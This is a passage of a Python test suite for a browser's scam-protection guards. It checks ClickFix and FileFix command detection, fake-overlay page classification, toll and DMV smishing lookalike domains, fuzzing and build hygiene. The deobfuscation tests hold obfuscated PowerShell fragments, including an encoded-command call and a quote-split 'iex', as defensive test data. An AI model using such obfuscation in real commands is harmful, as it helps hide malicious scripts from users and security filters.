            [self.probe_exe],
            input="\n".join(lines) + "\n",
            capture_output=True,
            text=True,
            encoding="utf-8",
            timeout=60,
        )
        self.assertEqual(done.returncode, 0, done.stderr)
        out = done.stdout.split("\n")[:-1]
        self.assertEqual(len(out), len(lines), (len(out), len(lines)))
        return out

    def test_clickfix_v2_deobfuscation_filefix_and_14_lolbins(self) -> None:
        answers = self.ask([f"cmd\t{to_hex(cmd)}" for cmd in CLICKFIX_V2_COMMANDS])
        for cmd, got in zip(CLICKFIX_V2_COMMANDS, answers, strict=True):
            with self.subTest(cmd=cmd[:80]):
                self.assertEqual(got, "1", f"Missed ClickFix v2 payload: {cmd[:100]!r}")

        deobf_cases = [
            (
                "\ufeffp\u200b\u00ado\u2060wershell -enc AAAA   # Verify ID: 12",
                "powershell -enc aaaa",
            ),
            (
                "\uff50\uff4f\uff57\uff45\uff52\uff53\uff48\uff45\uff4c\uff4c",
                "powershell",
            ),
            ("p''owershell -c \"'i'+'e'+'x'\"", 'powershell -c "iex"'),
        ]
        deobf_ans = self.ask([f"deobf\t{to_hex(src)}" for src, _ in deobf_cases])
        for (src, want), got in zip(deobf_cases, deobf_ans, strict=True):
            with self.subTest(src=src[:60]):
                self.assertEqual(got, want)

    def test_zero_fp_on_normal_developer_snippets_and_docs(self) -> None:
        answers = self.ask([f"cmd\t{to_hex(s)}" for s in NORMAL_DEV_SNIPPETS])
        fps = [
            s for s, got in zip(NORMAL_DEV_SNIPPETS, answers, strict=True) if got != "0"
        ]
        self.assertEqual(fps, [], f"False positives on normal snippets: {fps}")

    def test_on_page_clickfix_and_filefix_overlays_and_zero_fp_docs(self) -> None:
        hit_ans = self.ask(
            [
                f"page\t{to_hex(body)}\t{to_hex(head)}"
                for body, head, _ in CLICKFIX_PAGE_HITS
            ]
        )
        for (body, head, want_kind), got in zip(
            CLICKFIX_PAGE_HITS, hit_ans, strict=True
        ):
            flag, kind, reason = got.split("\t", 2)
            with self.subTest(head=head, body=body[:60]):
                self.assertEqual(flag, "1", f"Missed overlay: {body!r}")
                self.assertEqual(kind, want_kind)
                self.assertTrue(reason)
                self.assertNotIn("\u2014", reason)

        clean_ans = self.ask(
            [
                f"page\t{to_hex(body)}\t{to_hex(head)}"
                for body, head in CLICKFIX_PAGE_CLEAN
            ]
        )
        fps = []
        for (_body, head), got in zip(CLICKFIX_PAGE_CLEAN, clean_ans, strict=True):
            flag, kind, _ = got.split("\t", 2)
            if flag != "0" or kind != "none":
                fps.append((head, kind))
        self.assertEqual(fps, [], f"False positives on clean pages: {fps}")

    def test_toll_dmv_tax_smishing_lookalikes_and_authentic_domains(self) -> None:
        hit_ans = self.ask(
            [
                f"lookalike\t{to_hex(host)}\t{to_hex(site_of(host))}"
                for host, _ in SMISHING_LOOKALIKE_HITS
            ]
        )
        for (host, want), got in zip(SMISHING_LOOKALIKE_HITS, hit_ans, strict=True):
            with self.subTest(host=host):
                self.assertEqual(got, want)

        clean_ans = self.ask(
            [
                f"lookalike\t{to_hex(host)}\t{to_hex(site_of(host))}"
                for host in SMISHING_AUTHENTIC_CLEAN
            ]
        )
        fps = [
            (host, got)
            for host, got in zip(SMISHING_AUTHENTIC_CLEAN, clean_ans, strict=True)
            if got != "-"
        ]
        self.assertEqual(fps, [], f"False positives on authentic domains: {fps}")


class Wave24TabHelperAndSafetyLogTest(unittest.TestCase):
    def test_live_notification_guard_clickfix_fullscreen_drop_and_safety_log(
        self,
    ) -> None:
        vcvars = _probe_cache.find_vcvars()
        if not vcvars:
            self.skipTest("Visual Studio 2022 is not installed here")
        env, cl_exe = _probe_cache._vcvars_env(vcvars)

        with make_temp_dir("boring-w24b-helper-") as tmp:
            workdir = Path(tmp)
            stub_dir = workdir / "stubs"
            test_drm_and_notif_hooks._write_chromium_stubs(
                stub_dir, mock_win_shell=True
            )

            # Provide base/files/file_path.h stub and BrowserContext::GetPath()
            # so live RecordSafetyLogEventAsync and ClassifyClickFixPage paths
            # both compile and execute end-to-end.
            fp_hdr = stub_dir / "base" / "files" / "file_path.h"
            fp_hdr.parent.mkdir(parents=True, exist_ok=True)
            fp_hdr.write_text(
                textwrap.dedent(
                    """\
                    #pragma once
                    #include <string>
                    namespace base {
                    class FilePath {
                     public:
                      FilePath() = default;
                      explicit FilePath(std::string p) : path_(std::move(p)) {}
                      bool empty() const { return path_.empty(); }
                      std::string AsUTF8Unsafe() const { return path_; }
                     private:
                      std::string path_;
                    };
                    }  // namespace base
                    """
                ),
                encoding="utf-8",
            )

            bc_stub = stub_dir / "content" / "public" / "browser" / "browser_context.h"
            bc_text = bc_stub.read_text(encoding="utf-8")
            bc_text = bc_text.replace(
                "#pragma once\n",
                '#pragma once\n#include "base/files/file_path.h"\n',
            ).replace(
                "virtual bool IsOffTheRecord() { return off_the_record_; }",
                "virtual bool IsOffTheRecord() { return off_the_record_; }\n"
                "  virtual base::FilePath GetPath() const { return path_; }\n"
                "  base::FilePath path_;",
            )
            bc_stub.write_text(bc_text, encoding="utf-8")

            probe_cc = workdir / "wave24_helper_probe.cc"
            probe_cc.write_text(WAVE24_TAB_HELPER_BEHAVIOR_CC, encoding="utf-8")
            exe_path = workdir / "wave24_helper_probe.exe"

            cmd = [
                cl_exe,
                "/nologo",
                "/EHsc",
                "/std:c++20",
                "/W4",
                "/WX",
                "/O1",
                f"/I{stub_dir}",
                f"/I{CORE}",
                f"/Fo{workdir}{os.sep}",
                f"/Fe{exe_path}",
                str(probe_cc),
                str(GUARDS_DIR / "notification_guard.cc"),
                str(GUARDS_DIR / "qr_url_guard.cc"),
                str(CLICKFIX_CC),
                str(NOTIF_CC),
            ]
            build = subprocess.run(
                cmd,
                cwd=str(workdir),
                env=env,
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=180,
            )
            self.assertEqual(build.returncode, 0, build.stdout + build.stderr)

            run = subprocess.run(
                [str(exe_path)],
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=60,
            )
            self.assertEqual(run.returncode, 0, run.stdout + run.stderr)
            self.assertEqual(run.stdout.strip(), "W24B_TAB_HELPER_OK")


class Wave24FuzzerAndHygieneTest(unittest.TestCase):
    def test_fuzz_clickfix_v2_standalone_and_libfuzzer_syntax(self) -> None:
        vcvars = _probe_cache.find_vcvars()
        if not vcvars:
            self.skipTest("Visual Studio 2022 is not installed here")
        env, cl_exe = _probe_cache._vcvars_env(vcvars)

        with make_temp_dir("boring-w24b-fuzz-") as tmp:
            workdir = Path(tmp)
            exe_path = workdir / "fuzz_clickfix_v2.exe"
            build = subprocess.run(
                [
                    cl_exe,
                    "/nologo",
                    "/EHsc",
                    "/std:c++20",
                    "/W3",
                    "/WX",
                    "/O2",
                    f"/I{CORE}",
                    f"/Fo{workdir}{os.sep}",
                    f"/Fe{exe_path}",
                    str(FUZZ_CC),
                    str(SHELL_CC),
                    str(CLICKFIX_CC),
                ],
                cwd=str(workdir),
                env=env,
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=180,
            )
            self.assertEqual(build.returncode, 0, build.stdout + build.stderr)

            run = subprocess.run(
                [str(exe_path), "--iters=800"],
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=60,
            )
            self.assertEqual(run.returncode, 0, run.stdout + run.stderr)
            self.assertIn("fuzz_clickfix_v2: OK", run.stdout)

        clang_cl = find_clang_cl()
        if clang_cl:
            libfuzzer_check = subprocess.run(
                [
                    clang_cl,
                    "/nologo",
                    "/Zs",
                    "/std:c++20",
                    "/W4",
                    "/WX",
                    "-DFUZZING_BUILD_MODE_UNSAFE_FOR_PRODUCTION",
                    f"/I{CORE}",
                    str(FUZZ_CC),
                ],
                env=env,
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=120,
            )
            self.assertEqual(
                libfuzzer_check.returncode,
                0,
                libfuzzer_check.stdout + libfuzzer_check.stderr,
            )

    def test_gn_format_hygiene_and_zero_regex_invariants(self) -> None:
        owned_files = (
            SHELL_H,
            SHELL_CC,
            CLICKFIX_H,
            CLICKFIX_CC,
            NOTIF_H,
            NOTIF_CC,
            GUARDS_GN,
            BRANDS_INC,
            FUZZ_CC,
        )
        for path in owned_files:
            with self.subTest(file=path.name):
                raw = path.read_bytes()
                self.assertGreater(len(raw), 0, f"Zero-byte file: {path}")
                self.assertFalse(raw.startswith(b"\xef\xbb\xbf"), f"BOM in {path}")
                text = raw.decode("utf-8")
                self.assertIsNone(EM_DASH_RE.search(text), f"Em dash in {path}")
                self.assertIsNone(
                    FORBIDDEN_WORD_RE.search(text), f"Forbidden word in {path}"
                )

        # Pure C++20 and zero std::regex in shell_command and clickfix_page_guard.
        for path in (SHELL_H, SHELL_CC, CLICKFIX_H, CLICKFIX_CC):
            text = path.read_text(encoding="utf-8")
            with self.subTest(pure_cpp=path.name):
                self.assertNotIn("<regex>", text)
                self.assertNotIn("std::regex", text)
                self.assertNotIn('#include "base/', text)
                self.assertNotIn('#include "content/', text)
                self.assertNotIn('#include "chrome/', text)

        # Zero // nogncheck in notification_guard_tab_helper.{h,cc}.
        self.assertNotIn("nogncheck", NOTIF_H.read_text(encoding="utf-8"))
        self.assertNotIn("nogncheck", NOTIF_CC.read_text(encoding="utf-8"))

        # guards/BUILD.gn exposes source_set("clickfix_page_guard") with 0 deps
        # via public_deps of guards:guards, and passes gn format --dry-run.
        gn_text = GUARDS_GN.read_text(encoding="utf-8")
        self.assertIn('source_set("clickfix_page_guard")', gn_text)
        self.assertIn('":clickfix_page_guard",', gn_text)
        self.assertIn('"//components/boring/scam:family_safety",', gn_text)
        ss_block = gn_text.split('source_set("clickfix_page_guard")', 1)[1].split(
            "\n}", 1
        )[0]
        self.assertNotIn("deps =", ss_block)
        self.assertIn('"clickfix_page_guard.cc"', ss_block)
        self.assertIn('"clickfix_page_guard.h"', ss_block)

        gn_bin = (
            str(CHROMIUM_159_GN) if CHROMIUM_159_GN.is_file() else shutil.which("gn")
        )
        if gn_bin:
            fmt = subprocess.run(
                [gn_bin, "format", "--dry-run", str(GUARDS_GN)],
                capture_output=True,
                text=True,
                encoding="utf-8",
                timeout=30,
            )
            self.assertEqual(fmt.returncode, 0, fmt.stdout + fmt.stderr)


class Wave24Chromium159ClangClTest(unittest.TestCase):
    def test_read_only_chromium_159_clang_cl_zs_wx_on_4_guard_cc_files(self) -> None:
        if not (CHROMIUM_159_OUT / "build.ninja").is_file():
            self.skipTest(f"Chromium 159 build.ninja missing in {CHROMIUM_159_OUT}")
        fallback_gen = (
            CHROMIUM_159_FALLBACK_GEN
            if (
                CHROMIUM_159_FALLBACK_GEN / "base" / "debug" / "debugging_buildflags.h"
            ).is_file()
            else None
        )
        if (
            fallback_gen is None
            and not (
                CHROMIUM_159_OUT / "gen" / "base" / "debug" / "debugging_buildflags.h"
            ).is_file()
        ):
            self.skipTest("Chromium 159 generated headers missing")

        with make_temp_dir("boring-w24b-clang-") as td:
            gen_tmp = Path(td)
            trap_hdr = (
                gen_tmp
                / "components"
                / "boring"
                / "guards"
                / "notification_trap_scripts.h"
            )
            trap_hdr.parent.mkdir(parents=True, exist_ok=True)
            subprocess.run(
                [
                    sys.executable,
                    str(EMBED_SCRIPTS),
                    str(trap_hdr),
                    f"kNotificationTrapDetectScript={GUARDS_DIR / 'notification_trap_detect.js'}",
                ],
                check=True,
            )

            targets = (
                (
                    SHELL_CC,
                    "obj/components/boring/guards/guards/shell_command.obj",
                ),
                (
                    CLICKFIX_CC,
                    "obj/components/boring/guards/guards/shell_command.obj",
                ),
                (
                    NOTIF_CC,
                    "obj/components/boring/guards/guards/download_guard.obj",
                ),
                (
                    CLIPBOARD_CC,
                    "obj/components/boring/guards/guards/clipboard_guard.obj",
                ),
            )

            for src, like_obj in targets:
                with self.subTest(source=src.name):
                    base_cmd = check_compile.ninja_command(CHROMIUM_159_OUT, like_obj)
                    cmd = check_compile.retarget(base_cmd, src.resolve(), gen_tmp)
                    if (
                        cmd[0].lower().endswith(("ninja", "ninja.exe"))
                        or cmd[1:3] == ["-t", "msvc"]
                    ) and "--" in cmd:
                        cmd = cmd[cmd.index("--") + 1 :]
                    if "/" in cmd[0] or "\\" in cmd[0]:
                        cmd[0] = str((CHROMIUM_159_OUT / cmd[0]).resolve())
                    if fallback_gen is not None:
                        remapped: list[str] = []
                        for arg in cmd:
                            remapped.append(arg)
                            if arg in ("-Igen", "/Igen"):
                                remapped.append(f"-I{fallback_gen.as_posix()}")
                            elif arg.startswith(("-Igen/", "/Igen/")):
                                remapped.append(
                                    f"-I{(fallback_gen / arg[6:]).as_posix()}"
                                )
                        cmd = remapped
                    cmd.extend(
                        [
                            "/WX",
                            "/clang:-Wall",
                            "/clang:-Wextra",
                            "/clang:-Wno-missing-field-initializers",
                            "/clang:-Wmissing-designated-field-initializers",
                            "/clang:-Wno-unused-parameter",
                            "/clang:-Wexit-time-destructors",
                            "/clang:-Werror",
                        ]
                    )
                    done = subprocess.run(
                        cmd,
                        cwd=CHROMIUM_159_OUT,
                        capture_output=True,
                        text=True,
                        encoding="utf-8",
                        errors="replace",
                        timeout=180,
                    )
                    self.assertEqual(
                        done.returncode,
                        0,
                        f"clang-cl /Zs /WX failed on {src.name}:\n{done.stdout}\n{done.stderr}",
                    )


if __name__ == "__main__":
    unittest.main()
